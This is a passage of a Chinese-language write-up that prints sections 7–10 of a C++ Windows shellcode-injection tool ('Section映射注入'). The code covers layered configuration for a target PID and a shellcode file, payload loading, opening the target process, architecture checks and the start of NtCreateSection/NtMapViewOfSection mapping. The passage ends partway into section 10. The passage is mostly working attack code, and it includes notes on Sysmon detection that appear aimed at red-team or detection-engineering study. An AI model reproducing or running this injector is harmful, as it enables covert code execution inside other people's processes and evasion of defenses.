// 返回 0 表示本层可用（含“默认路径不存在而跳过”），1 表示显式指定的配置不可读（E_ARG），
// 3 表示内容不合规（E_JSON）；失败时通过 log 写出 config.load 事件，out 中已解析内容由调用方忽略。
static int read_config_file(const std::wstring& path, bool explicit_path,
                            std::map<std::string, JsonValue>& out, size_t& unknown, const Logger& log) {
    // 以只读、共享读方式打开；不存在或不可读都返回 INVALID_HANDLE_VALUE
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 显式路径（--config 或 CSKF_CONFIG）不可读属于用户输入错误：记 ERROR，退出码 1（E_ARG）
        if (explicit_path) {
            log.emit("ERROR", "config.load", 1, "explicit config file not readable",
                     "E_ARG: CreateFileW failed " + std::to_string(e));
            return 1;
        }
        // 默认路径不存在时跳过 JSON 层，配置仍可由环境变量与命令行提供；记 DEBUG 便于排查
        log.emit("DEBUG", "config.load", 0, "default config not present, skip json layer");
        return 0; // 默认路径不存在时跳过 JSON 层
    }
    // FileGuard 保证后续任何 return 都会关闭该文件句柄
    FileGuard fg{h};
    LARGE_INTEGER sz{};
    // 大小护栏：D02 规定配置文件 <=1 MiB；查询失败、负值或超限都按 E_JSON（退出码 3）拒绝
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > 1048576LL) {
        log.emit("ERROR", "config.load", 3, "config size invalid or over 1 MiB", "E_JSON: size");
        return 3;
    }
    // 读全文件并核对实际读到的字节数与文件大小一致，防止读取中途被截断或改写
    std::string raw;
    if (!read_all_file(h, raw) || raw.size() != static_cast<size_t>(sz.QuadPart)) {
        log.emit("ERROR", "config.load", 3, "config read short", "E_JSON: ReadFile");
        return 3;
    }
    // 拒绝 UTF-8 BOM（EF BB BF）：D02 要求 UTF-8 无 BOM，带 BOM 时首字节不是 '{'，会让解析失败且难定位
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEFu &&
        static_cast<unsigned char>(raw[1]) == 0xBBu && static_cast<unsigned char>(raw[2]) == 0xBFu) {
        log.emit("ERROR", "config.load", 3, "config has UTF-8 BOM", "E_JSON: BOM"); return 3;
    }
    // 整份文本必须是合法 UTF-8，否则 E_JSON；此检查先于解析，避免把非法字节带进日志 msg
    if (!is_valid_utf8(raw)) { log.emit("ERROR", "config.load", 3, "config is not UTF-8", "E_JSON: utf8"); return 3; }
    // 解析顶层对象：顶层非对象、重复键、语法错误、尾随内容都返回 false，err 带具体原因
    std::string err;
    if (!JsonParser(raw).parse_object(out, err)) {
        log.emit("ERROR", "config.load", 3, "config json invalid: " + err, "E_JSON: parse"); return 3;
    }
    // 已知字段白名单：只有 target_pid、shellcode_file、log_level 会被读取，其余只计数
    static const char* kKnown[] = {"target_pid", "shellcode_file", "log_level"};
    for (const auto& kv : out)
        if (std::find(std::begin(kKnown), std::end(kKnown), kv.first.c_str()) == std::end(kKnown)) ++unknown;
    return 0; // 未知字段忽略并只计数，不打印值
}
```
条件：见卡头前提；本段另需配置文件路径存在（显式指定时）或默认路径可缺省，文件 ≤1 MiB、UTF-8 无 BOM。
检测/噪声：`CreateFileW` 只读打开配置文件（默认路径或 `--config`/`CSKF_CONFIG` 指定路径），不产生目标侧改动；失败时写 `config.load` 日志；配置值不写入日志，未知字段只记一次计数告警且不打印字段名与值。

### 7. 命令行解析（parse_cli）

本段解析命令行：`--help` 立即置位返回，`--selftest` 置位继续，六个带值选项分别写入 `Options` 或由引用参数带回待合并的原始值。`--pid` 只记原始文本、`--log-level` 与 `--mode` 只记字符串，枚举与范围校验留到四层合并之后；`--wait-ms` 在解析时即校验严格十进制与 `100..600000` 闭区间。缺值、空值、越界、未知参数返回 1（`E_ARG`），错误说明直接写 `stderr`。

```cpp
// Section映射注入.cpp 第 7/11 段：命令行解析（parse_cli）
// parse_cli 从左到右扫描 argv：--help 立即返回（不读后续参数）；--selftest 置位继续；
// 其余六个带值选项依次写入 Options 或由引用参数带回（has_pid/pid_text 留给后面与 JSON、环境变量合并，
// has_cfg/cli_cfg 决定配置文件入口）。返回 0 表示解析完成（含 --help），1 表示参数错误（缺值、空值、
// --wait-ms 越界或非十进制、未知参数）；错误说明直接写 stderr，调用方随后记 fatal 日志并退出 1（E_ARG）。
static int parse_cli(int argc, wchar_t** argv, Options& opt,
                     bool& has_pid, std::string& pid_text, bool& has_cfg, std::wstring& cli_cfg) {
    for (int i = 1; i < argc; ++i) {
        // 命令行是宽字符，先转 UTF-8 再做选项名与数值比较，避免代码页差异
        std::string a = utf8_from_wide(argv[i]);
        // --help 是唯一“立即生效”的选项：置位后不再解析后续参数，由调用方打印用法并退出 0
        if (a == "--help") { opt.help = true; return 0; }
        if (a == "--selftest") { opt.selftest = true; continue; }
        // val：取当前选项的下一个 argv 作为值，同时把索引 i 前移。返回 0 表示取到非空值；
        // 返回 1 表示缺值或空值，错误文本写 stderr（此时日志阈值尚未按最终级别生效，直接用 fprintf）。
        auto val = [&](const char* name, std::string& v) -> int {
            if (i + 1 >= argc) { std::fprintf(stderr, "missing value for %s\n", name); return 1; }
            v = utf8_from_wide(argv[++i]);
            if (v.empty()) { std::fprintf(stderr, "empty value for %s\n", name); return 1; }
            return 0;
        };
        std::string v;
        // --pid 只记原始文本与“是否给出”标记，十进制校验与 PID 护栏放到四层合并之后统一做
        if (a == "--pid") { if (val("--pid", v)) return 1; has_pid = true; pid_text = v; }
        // --shellcode / --config 需转成宽字符路径；转出空串说明不是合法 UTF-8，按参数错误返回 1
        else if (a == "--shellcode") { if (val("--shellcode", v)) return 1; opt.shellcode_file = wide_from_utf8(v); if (opt.shellcode_file.empty()) return 1; }
        else if (a == "--config") { if (val("--config", v)) return 1; cli_cfg = wide_from_utf8(v); if (cli_cfg.empty()) return 1; has_cfg = true; }
        // --log-level / --mode 只存字符串，枚举校验留给合并阶段（先合并才能确定最终值）
        else if (a == "--log-level") { if (val("--log-level", v)) return 1; opt.log_level = v; }
        else if (a == "--mode") { if (val("--mode", v)) return 1; opt.mode = v; }
        // --wait-ms 必须同时满足严格十进制与 100..600000 闭区间，否则报错返回 1
        else if (a == "--wait-ms") {
            if (val("--wait-ms", v)) return 1;
            uint32_t ms = 0;
            if (!parse_u32_decimal(v, ms) || ms < 100u || ms > 600000u) { std::fprintf(stderr, "--wait-ms must be 100..600000\n"); return 1; }
            opt.wait_ms = ms;
        } else { std::fprintf(stderr, "unknown argument: %s\n", a.c_str()); return 1; } // 未识别选项
    }
    return 0;
}
```
条件：见卡头前提；本段另需命令行由调用方以宽字符 `argv` 传入（`wmain` 入口）。
检测/噪声：无独立行为，随主流程（四层配置合并）触发；参数错误时直接向 `stderr` 写一行说明，不产生系统遥测。

### 8. 四层配置合并、桩文件读取与离线自检

本段按「编译期宏（`Options` 初值）→ JSON → `CSKF_*` 环境变量 → 命令行」合并 `pid`、`shellcode_file`、`log_level`，再校验 `mode`、路径长度与 PID 护栏（拒绝 0、4 与自身 PID），最后读取自备桩并核对 1 B–16 MiB 与完整读入。返回 0 表示配置与载荷就绪，其余为退出码（1/2/3/4），失败已记 `fatal` 或 `payload.load` 日志。`run_selftest` 作为离线自检分支只写三条自检日志并返回 0，不打开进程、不映射内存、不建线程。

```cpp
// Section映射注入.cpp 第 8/11 段：四层配置合并、桩文件读取与离线自检
// load_options_and_payload 先解析命令行，再按「编译期宏（Options 初值）→ JSON → CSKF_* 环境变量 → 命令行」
// 逐层覆盖 pid、shellcode_file、log_level，随后校验 mode、路径长度与 PID 护栏，最后读取并校验桩文件；
// 返回 0 表示配置与载荷就绪，其他值为退出码（1=E_ARG、2=E_INTERNAL、3=E_VERIFY、4=E_PERM），失败均已记 fatal/payload.load 日志。
// run_selftest 只输出三条自检日志并返回 0，不打开进程、不映射内存、不创建线程。
static int load_options_and_payload(int argc, wchar_t** argv, Options& opt,
                                    std::vector<uint8_t>& payload, Logger& log) {
    // 命令行解析：has_pid/pid_text 记录 --pid 原始值，has_cfg/cli_cfg 记录 --config 入口
    bool has_pid = false, has_cfg = false; std::string pid_text; std::wstring cli_cfg;
    if (parse_cli(argc, argv, opt, has_pid, pid_text, has_cfg, cli_cfg) != 0) {
        log.emit("ERROR", "fatal", 1, "command line parse failed", "E_ARG: cli"); return 1;
    }
    // --help 优先级最高：打印用法到 stdout 并返回 0，不写日志、不读配置、不打开任何句柄
    if (opt.help) {
        std::fputs("usage: Section映射注入 --pid <PID> --shellcode <FILE> [--config <JSON>] "
                   "[--log-level DEBUG|INFO|WARN|ERROR] [--mode rwx|rw-then-rx] "
                   "[--wait-ms 100..600000] [--selftest] [--help]\n", stdout);
        return 0;
    }
    // 配置文件入口优先级：--config > CSKF_CONFIG > 编译期宏 CSKF_CONFIG_DEFAULT；
    // explicit 标记（has_cfg || 环境变量非空）传给 read_config_file，决定“不存在”是报错还是跳过
    std::wstring env_cfg = get_env_wide(L"CSKF_CONFIG");
    opt.config_file = has_cfg ? cli_cfg : (!env_cfg.empty() ? env_cfg : wide_from_utf8(CSKF_CONFIG_DEFAULT));
    // 路径长度护栏：Windows 传统路径上限 260 字符（MAX_PATH），超长直接 E_ARG
    if (opt.config_file.size() > 260) { log.emit("ERROR", "fatal", 1, "config path over 260 chars", "E_ARG: config path"); return 1; }
    log.emit("DEBUG", "config.load", 0, "merging cli > env > json > macro");

    // 编译期默认宏已在 Options 初值；依次叠加 JSON、环境变量、命令行
    // JSON 层：解析结果在 jmap，unknown 为未知字段计数（只计数、不打印字段值）
    std::map<std::string, JsonValue> jmap; size_t unknown = 0;
    int rc = read_config_file(opt.config_file, has_cfg || !env_cfg.empty(), jmap, unknown, log);
    if (rc != 0) return rc; // 显式配置不可读(1)或 JSON 不合规(3)时不再继续合并
    // JSON target_pid：必须是数字字面量且能按严格十进制解析为 uint32，否则 E_VERIFY（退出码 3）
    auto it = jmap.find("target_pid");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::Number || !parse_u32_decimal(it->second.text, opt.pid)) {
            log.emit("ERROR", "fatal", 3, "json target_pid invalid", "E_VERIFY: target_pid"); return 3;
        }
    }
    // JSON shellcode_file：必须是字符串且为合法 UTF-8（整份文本已校验，这里复核解码结果）
    it = jmap.find("shellcode_file");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::String || !is_valid_utf8(it->second.text)) {
            log.emit("ERROR", "fatal", 3, "json shellcode_file invalid", "E_VERIFY: shellcode_file"); return 3;
        }
        opt.shellcode_file = wide_from_utf8(it->second.text);
    }
    // JSON log_level：必须是字符串，枚举合法性在合并结束后统一校验
    it = jmap.find("log_level");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::String) { log.emit("ERROR", "fatal", 3, "json log_level invalid", "E_VERIFY: log_level"); return 3; }
        opt.log_level = it->second.text;
    }
    // 未知字段只告警一次并给数量，不输出字段名与值
    if (unknown > 0) log.emit("WARN", "config.unknown", 0, "config: " + std::to_string(unknown) + " unknown field(s) ignored");

    // 环境变量层：CSKF_TARGET_PID 非空时必须为严格十进制，否则 E_VERIFY（退出码 3）；
    // CSKF_SHELLCODE_FILE 与 CSKF_LOG_LEVEL 非空即覆盖 JSON 层
    std::wstring e = get_env_wide(L"CSKF_TARGET_PID");
    if (!e.empty() && !parse_u32_decimal(utf8_from_wide(e), opt.pid)) {
        log.emit("ERROR", "fatal", 3, "env CSKF_TARGET_PID invalid", "E_VERIFY: target_pid"); return 3;
    }
    e = get_env_wide(L"CSKF_SHELLCODE_FILE"); if (!e.empty()) opt.shellcode_file = e;
    e = get_env_wide(L"CSKF_LOG_LEVEL"); if (!e.empty()) opt.log_level = utf8_from_wide(e);
    // 命令行层：--pid 非十进制属于参数错误（退出码 1），与 JSON/环境变量的 E_VERIFY 区分
    if (has_pid && !parse_u32_decimal(pid_text, opt.pid)) {
        log.emit("ERROR", "fatal", 1, "cli --pid invalid", "E_ARG: target_pid"); return 1;
    }
    // 合并完成后才设置日志阈值：级别非枚举时直接写 stderr 返回 1，此时日志器尚未按最终级别过滤
    log.threshold = level_rank(opt.log_level);
    if (log.threshold < 0) { std::fprintf(stderr, "invalid log_level\n"); return 1; }
    // 选项校验：mode 只允许 rwx 或 rw-then-rx；桩文件路径不得为空且不超过 260 字符
    if (opt.mode != "rwx" && opt.mode != "rw-then-rx") { log.emit("ERROR", "fatal", 1, "invalid mode", "E_ARG: mode"); return 1; }
    if (opt.shellcode_file.empty() || opt.shellcode_file.size() > 260) {
        log.emit("ERROR", "fatal", 1, "shellcode path empty or over 260 chars", "E_ARG: shellcode_file"); return 1;
    }
    // PID 护栏：0 为 System 空闲、4 为 System、禁止注入当前进程
    // 0（System Idle）、4（System）与自身 PID 都拒绝，避免误伤系统进程或自注入
    if (opt.pid == 0u || opt.pid == 4u || opt.pid == GetCurrentProcessId()) {
        log.emit("ERROR", "fatal", 1, "target pid rejected: " + std::to_string(opt.pid), "E_ARG: pid guard"); return 1;
    }
    // 记录合并结果：只含 PID、模式、等待毫秒数、日志级别与桩文件路径，不含任何凭据
    log.emit("INFO", "config.loaded", 0, "config loaded: pid=" + std::to_string(opt.pid) +
             " mode=" + opt.mode + " wait_ms=" + std::to_string(opt.wait_ms) +
             " log_level=" + opt.log_level + " payload=" + utf8_from_wide(opt.shellcode_file));

    // 读取自备测试桩：1 B–16 MiB；不存在=1、空/超限=3、拒绝访问=4、I/O 错误=2
    HANDLE h = CreateFileW(opt.shellcode_file.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        // 按 GetLastError 分类退出码：文件/路径不存在 -> 1(E_NOT_FOUND)，拒绝访问 -> 4(E_PERM)，其余 -> 2(E_INTERNAL)
        DWORD err = GetLastError();
        int code = (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND) ? 1
                 : (err == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "payload.load", code, "open shellcode file failed",
                 (code == 1 ? "E_NOT_FOUND" : code == 4 ? "E_PERM" : "E_INTERNAL") +
                 ": GetLastError=" + std::to_string(err));
        return code;
    }
    // FileGuard 兜底关闭句柄；大小查询失败属于内部错误（2），负值同样拒绝
    FileGuard fg{h}; LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) {
        log.emit("ERROR", "payload.load", 2, "GetFileSizeEx failed", "E_INTERNAL: size"); return 2;
    }
    // 载荷长度护栏：空文件或超过 16 MiB 都按 E_VERIFY（3）拒绝，不分配内存
    if (sz.QuadPart == 0 || sz.QuadPart > 16777216LL) {
        log.emit("ERROR", "payload.load", 3, "shellcode size out of 1 B..16 MiB", "E_VERIFY: payload size"); return 3;
    }
    // 按已知大小一次性分配，再以 64 KiB 分块读满；读取失败或提前 EOF 时清空 payload 并返回 2
    payload.resize(static_cast<size_t>(sz.QuadPart));
    DWORD off = 0;
    while (off < payload.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(payload.size() - off, 65536u)), got = 0;
        if (!ReadFile(h, &payload[off], want, &got, nullptr) || got == 0) {
            payload.clear(); // 不把半截载荷留给后续流程
            log.emit("ERROR", "payload.load", 2, "ReadFile failed or short", "E_INTERNAL: payload"); return 2;
        }
        off += got;
    }
    // 载荷就绪：bytes 字段记录实际字节数，日志不输出载荷内容
    log.emit("INFO", "payload.loaded", 0, "shellcode loaded: " + std::to_string(payload.size()) + " bytes",
             "", static_cast<long long>(payload.size()));
    return 0;
}
// run_selftest：离线自检。输入为已合并校验的 Options 与日志器；输出三条日志（selftest.begin/selftest.log/selftest.ok）
// 并返回 0；不调用 OpenProcess、NtCreateSection、NtMapViewOfSection、RtlCreateUserThread，不产生目标侧行为，无失败分支。
static int run_selftest(const Options& opt, const Logger& log) {
    // 开始标记：证明程序已进入自检分支
    log.emit("INFO", "selftest.begin", 0, "offline selftest start");
    // 用一条带 bytes/duration_ms 的日志验证可选字段序列化（两个值均为 0，便于调用方检查字段顺序）
    log.emit("INFO", "selftest.log", 0, "stderr json lines format ok", "", 0, 0);
    // 结束标记：回显最终 pid 与 mode，便于确认配置合并结果
    log.emit("INFO", "selftest.ok", 0, "offline selftest ok: pid=" + std::to_string(opt.pid) +
             " mode=" + opt.mode);
    return 0;
}
```
条件：见卡头前提；本段另需 `<SHELLCODE_FILE>` 为自备无害桩（1 B–16 MiB）且进程可读，`<CONFIG_FILE>` 可选。
检测/噪声：`CreateFileW` 只读打开桩文件（与配置文件读取各一次文件打开），写 `config.loaded`/`payload.loaded` 日志到 `stderr`；`--selftest` 只输出 `selftest.begin`/`selftest.log`/`selftest.ok` 三条日志，不打开目标进程、不映射内存、不创建线程。

### 9. 注入上下文、清理辅助与主流程前置校验

本段先定义 `InjectCtx` 共享上下文与 `unmap_view`/`cleanup_ctx` 两个清理辅助，再完成注入主流程的前置步骤：解析 ntdll 导出、`OpenProcess(0x43A)` 取最小权限、`IsWow64Process2` 校验双端有效机器类型为 `0x8664`、按系统页大小向上取整计算 Section 大小。输入为已校验的选项、日志器与桩字节，输出为填充好的 `InjectCtx` 并转交第 10、11 段；导出解析失败退出 2、打开被拒退出 4、架构不符退出 3、尺寸溢出退出 3，失败路径只记日志，不创建 Section 与线程。

```cpp
// Section映射注入.cpp 第 9/11 段：注入上下文、清理辅助与主流程前置校验
// 本段定义 InjectCtx（跨阶段共享的句柄与视图状态）、unmap_view/cleanup_ctx 两个清理辅助，以及 run_inject 的前半段：
// 解析 ntdll 导出、OpenProcess(0x43A)、IsWow64Process2 双端 AMD64 校验、按页对齐计算 Section 大小。
// run_inject 随后调用第 10 段的 inject_map_and_write 与第 11 段的 inject_start_thread_and_reap 完成注入与回收。
// 原 run_inject 加注释后超过单块 200 行上限，这里按职责拆出两个阶段子函数，语句、日志与返回码与原实现一致。

// ---------- 5. 注入主流程 ----------
// InjectCtx：一次注入中跨阶段共享的状态。所有字段初值为空/false，表示尚未创建或映射；
// cleanup_ctx 按这些标志决定解除哪一侧视图、关闭哪个句柄，因此每个阶段在成功后才把对应标志置真。
struct InjectCtx {
    NtApi nt{};                  // 已解析的 ntdll 函数指针表，由 resolve_nt_api 成功后填入
    HANDLE hProc = nullptr;      // 目标进程句柄，所有权仍在 run_inject 的 proc_guard，这里只借用
    HANDLE hSection = nullptr;   // 匿名 Section 句柄，NtCreateSection 输出，由 cleanup_ctx 或收尾阶段 NtClose
    PVOID local_base = nullptr;  // 本进程视图基址（RW），仅用于 memcpy 写入，线程启动前解除
    PVOID remote_base = nullptr; // 目标进程视图基址，作为 RtlCreateUserThread 的入口与参数
    bool local_mapped = false;   // 本进程视图当前是否映射，成功解除后置 false
    bool remote_mapped = false;  // 目标视图当前是否映射，线程结束并解除后置 false
    HANDLE hThread = nullptr;    // 远程线程句柄，RtlCreateUserThread 输出，由 cleanup_ctx 或收尾阶段 CloseHandle
    SIZE_T view_size = 0;        // 按系统页大小向上取整后的 Section 大小，MaximumSize 与两视图共用
};
// unmap_view：解除某一侧的 Section 视图并记日志。输入 proc 为进程句柄（本进程或目标），base 为视图基址，
// side 为日志用侧别名（"local"/"target"），mapped 为该侧映射标志（成功解除后清零），ok_ev/fail_ev 为成功/失败事件名。
// 返回 NTSTATUS：base 为空时直接返回 0（无需解除）；解除成功返回调用状态并记 INFO，失败记 ERROR（emit_nt_fail）并原样返回。
static LONG unmap_view(const NtApi& nt, const Logger& log, HANDLE proc, PVOID base, const char* side, bool& mapped,
                       const char* ok_ev, const char* fail_ev) {
    if (!base) return 0; // 从未映射过，无事可做
    LONG st = nt.unmap_view(proc, base); // 注意：目标视图只能在线程结束后调用
    // 成功：清掉映射标志并记 INFO；失败：按 NTSTATUS 分类记 ERROR，标志保持 true 便于上层判断
    if (NT_SUCCESS(st)) { mapped = false;
        log.emit("INFO", ok_ev, 0, std::string(side) + " section view unmapped: base=" + hex_ptr(base)); }
    else emit_nt_fail(log, fail_ev, std::string(side) + " NtUnmapViewOfSection", st, "base=" + hex_ptr(base));
    return st;
}
// cleanup_ctx：统一的失败/超时清理。输入 keep_remote 为 true 时保留目标视图（线程可能仍在运行，不得解除），
// 只记 cleanup.skip 告警；为 false 时先解除目标视图。随后按需解除本进程视图、NtClose Section、CloseHandle 线程句柄。
// 无返回值、不抛出；各步骤都按标志判空，可重复调用（已关闭的句柄会置空）。
static void cleanup_ctx(InjectCtx& ctx, const Logger& log, bool keep_remote) {
    // 目标视图：线程未创建或已结束时解除；线程仍活跃时保留并告警，避免解除正在执行的 RIP 所在页
    if (!keep_remote && ctx.remote_mapped)
        (void)unmap_view(ctx.nt, log, ctx.hProc, ctx.remote_base, "target", ctx.remote_mapped, "unmap.remote_ok", "unmap.remote_fail");
    else if (keep_remote)
        log.emit("WARN", "cleanup.skip", 2, "target view kept mapped while thread may still run: base=" + hex_ptr(ctx.remote_base));
    // 本进程视图：正常流程在启动线程前已解除（标志为 false），只有中途失败时才会在这里补解除
    if (ctx.local_mapped)
        (void)unmap_view(ctx.nt, log, GetCurrentProcess(), ctx.local_base, "local", ctx.local_mapped, "unmap.local_ok", "unmap.local_fail");
    // Section 句柄：NtClose 无论成功失败都置空，避免重复关闭；失败只记 WARN，不改变调用方退出码
    if (ctx.hSection) { // 视图持有 Section 对象引用，关闭句柄不撤销已映射视图
        LONG st = ctx.nt.close(ctx.hSection);
        log.emit(NT_SUCCESS(st) ? "INFO" : "WARN", "cleanup.section", 0,
                 "NtClose(section): " + nt_status_text(st));
        ctx.hSection = nullptr;
    }
    // 线程句柄：CloseHandle 后置空；线程对象可能已结束，句柄仍需显式关闭
    if (ctx.hThread) { CloseHandle(ctx.hThread); ctx.hThread = nullptr; }
}
// 两个阶段函数定义在第 10、11 段，这里先给原型，让 run_inject 的调度顺序与阅读顺序一致。
// inject_map_and_write：创建 Section、映射两端视图、写入载荷并解除本进程视图；返回 0 或退出码（失败时已完成清理）。
static int inject_map_and_write(const Options& opt, const Logger& log, const std::vector<uint8_t>& payload, InjectCtx& ctx);
// inject_start_thread_and_reap：创建远程线程、等待结束、读取退出码并完成目标视图与句柄回收；返回 0 或退出码。
static int inject_start_thread_and_reap(const Options& opt, const Logger& log, InjectCtx& ctx);

// run_inject：注入主流程入口。输入为已校验的选项、日志器与桩字节；返回进程退出码（0 成功，1/2/3/4 见 D02 第 5.1 节）。
// 本函数负责：解析 ntdll 导出、打开目标进程（0x43A 最小权限，proc_guard 兜底关闭）、校验双端 AMD64、
// 计算页对齐的 Section 大小，然后依次调用 inject_map_and_write 与 inject_start_thread_and_reap；
// 任一前置步骤失败都在本函数内记日志并直接返回对应退出码，不创建 Section、不创建线程。
static int run_inject(const Options& opt, const Logger& log, const std::vector<uint8_t>& payload) {
    // 解析 ntdll 导出：失败说明运行环境异常，记 fatal 并返回 2（E_INTERNAL），此时尚未打开目标进程
    NtApi nt{};
    if (!resolve_nt_api(nt)) { log.emit("ERROR", "fatal", 2, "ntdll export resolution failed", "E_INTERNAL: ntdll"); return 2; }

    // 0x43A = CREATE_THREAD(0x2)|VM_OPERATION(0x8)|VM_READ(0x10)|VM_WRITE(0x20)|QUERY_INFORMATION(0x400)
    // 打开目标进程：只请求注入所需的最小权限组合，不请求 PROCESS_ALL_ACCESS
    HANDLE hProc = OpenProcess(0x043Au, FALSE, opt.pid);
    if (!hProc) {
        // 失败按错误码分类：ERROR_ACCESS_DENIED（含 PPL/受保护进程）-> 4(E_PERM)，其余 -> 2(E_INTERNAL)
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "openprocess.fail", code, "OpenProcess failed: mask=0x43A GetLastError=" + std::to_string(e),
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": OpenProcess");
        return code;
    }
    // HandleGuard：局部 RAII 守卫，任何 return 或异常离开 run_inject 时关闭目标进程句柄；禁止拷贝防止重复关闭
    struct HandleGuard { HANDLE h; ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
        HandleGuard(const HandleGuard&) = delete; HandleGuard& operator=(const HandleGuard&) = delete; } proc_guard{hProc};
    // 记录打开成功：只含 PID 与掩码，日志可与 Sysmon 10（ProcessAccess）按时间与 PID 对齐
    log.emit("INFO", "openprocess.ok", 0, "process opened: pid=" + std::to_string(opt.pid) + " mask=0x43A");

    // WOW64 目标在 pProcessMachine 给出 32 位类型；两端有效机器类型均须为 AMD64
    // IsWow64Process2：对本进程与目标各查一次；sm/tm 为 pProcessMachine（32 位运行时类型），sn/tn 为原生机器类型
    USHORT sm = 0, sn = 0, tm = 0, tn = 0;
    if (!IsWow64Process2(GetCurrentProcess(), &sm, &sn) || !IsWow64Process2(hProc, &tm, &tn)) {
        // 查询失败按错误码分类：拒绝访问 -> 4，其余 -> 2；此时尚未创建 Section
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "arch.fail", code, "IsWow64Process2 failed",
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": IsWow64Process2"); return code;
    }
    // 有效机器类型：pProcessMachine 为 IMAGE_FILE_MACHINE_UNKNOWN（0）表示非 WOW64 进程，取 pNativeMachine；
    // 否则取 pProcessMachine（如 32 位进程运行在 x64 上时为 0x14C）
    USHORT se = (sm == IMAGE_FILE_MACHINE_UNKNOWN) ? sn : sm;
    USHORT te = (tm == IMAGE_FILE_MACHINE_UNKNOWN) ? tn : tm;
    // 两端有效类型必须都是 IMAGE_FILE_MACHINE_AMD64（0x8664），否则 E_VERIFY（退出码 3），不创建 Section
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64) {
        log.emit("ERROR", "arch.fail", 3, "architecture mismatch: self=" + hex_u32(se) +
                 " target=" + hex_u32(te) + " expected=0x8664", "E_VERIFY: AMD64 only"); return 3;
    }
    log.emit("INFO", "arch.ok", 0, "both processes are IMAGE_FILE_MACHINE_AMD64 (0x8664)");

    // Section 大小：取系统页大小与 4 KiB 的较大者，把载荷长度向上取整到页边界；
    // 向上取整保证最后一页不足一页时也被完整提交，取整后的值同时作为 MaximumSize 与两视图的期望大小
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    ULONG page = (si.dwPageSize >= kPageSize) ? si.dwPageSize : kPageSize;
    uint64_t aligned = (static_cast<uint64_t>(payload.size()) + page - 1u) / page * page;
    // 溢出护栏：aligned 为 0 或超过 16 MiB 再加一页（上限来自载荷 16 MiB 限制）都按 E_VERIFY 拒绝
    if (aligned == 0 || aligned > 16777216ULL + page) {
        log.emit("ERROR", "fatal", 3, "aligned size overflow", "E_VERIFY: size"); return 3;
    }
    SIZE_T view_size = static_cast<SIZE_T>(aligned);

    // 把已解析的 ntdll 表、目标进程句柄与 Section 大小放进共享上下文，供后续阶段与清理辅助使用
    InjectCtx ctx{};
    ctx.nt = nt; ctx.hProc = hProc; ctx.view_size = view_size;
    // 第 10 段：创建 Section、映射本进程与目标视图、写入载荷并解除本进程视图；失败时该函数已清理并返回退出码
    int rc = inject_map_and_write(opt, log, payload, ctx);
    if (rc != 0) return rc;
    // 第 11 段：创建远程线程、等待结束并回收目标视图与句柄；返回值即进程退出码
    return inject_start_thread_and_reap(opt, log, ctx);
}
```
条件：见卡头前提；本段另需目标进程存在且可按 `0x43A` 打开，注入端与目标均为 AMD64。
检测/噪声：`OpenProcess(0x43A)`（Sysmon 10 ProcessAccess，掩码属最小权限组合）、`IsWow64Process2` 查询（无独立事件）；本段不创建 Section 或线程，失败时只写 `openprocess.fail`/`arch.fail`/`fatal` 日志。

### 10. Section 创建、双视图映射、写入与本地视图解除

本段以 `SEC_COMMIT` 与 `PAGE_EXECUTE_READWRITE` 创建匿名 Section（`ObjectName=NULL`、`FileHandle=NULL`、`MaximumSize` 为页对齐长度），先在本进程映射 `PAGE_READWRITE` 视图并核对基址 4 KiB 对齐与视图大小，再在目标进程映射目标视图（`--mode rwx` 为 `PAGE_EXECUTE_READWRITE`，默认 `rw-then-rx` 为 `PAGE_EXECUTE_READ`）。写入经本进程视图 `memcpy` 完成，随后 `FlushInstructionCache`（失败仅告警）并立即解除本进程可写视图，消除 RW 别名。任何失败都调用 `cleanup_ctx(false)` 逆序清理并返回按 NTSTATUS 分类的退出码（4/3/2），对齐或尺寸护栏失败固定返回 3。

```cpp
// Section映射注入.cpp 第 10/11 段：Section 创建、双视图映射、写入与本地视图解除
// inject_map_and_write 以 SEC_COMMIT + PAGE_EXECUTE_READWRITE 创建匿名 Section，先在本进程映射 PAGE_READWRITE
// 视图并核对基址 4 KiB 对齐与视图大小，再在目标进程映射目标视图（--mode rwx 为 RWX，默认 rw-then-rx 为 RX），
// 通过本进程视图 memcpy 写入载荷、FlushInstructionCache 后立即解除本进程可写视图。
// 返回 0 表示两视图就绪且本进程视图已解除；任何失败都调用 cleanup_ctx(false) 逆序清理并返回对应退出码。
static int inject_map_and_write(const Options& opt, const Logger& log, const std::vector<uint8_t>& payload, InjectCtx& ctx) {
    // 创建匿名 Section：ObjectName=NULL、FileHandle=NULL、SEC_COMMIT、RWX 原型页
    // 属性全零：Length 填自身大小，Attributes=0 不设 OBJ_INHERIT，避免句柄扩散；ObjectName 为空即匿名对象
    CSKF_OBJECT_ATTRIBUTES oa{};
    oa.Length = sizeof(oa); oa.Attributes = 0; // 不设 OBJ_INHERIT，避免句柄扩散
    // MaximumSize 取页对齐后的 view_size；PageAttributes 用 PAGE_EXECUTE_READWRITE，使 RWX 与 RX 两种目标视图都兼容
    LARGE_INTEGER max_size{}; max_size.QuadPart = static_cast<LONGLONG>(ctx.view_size);
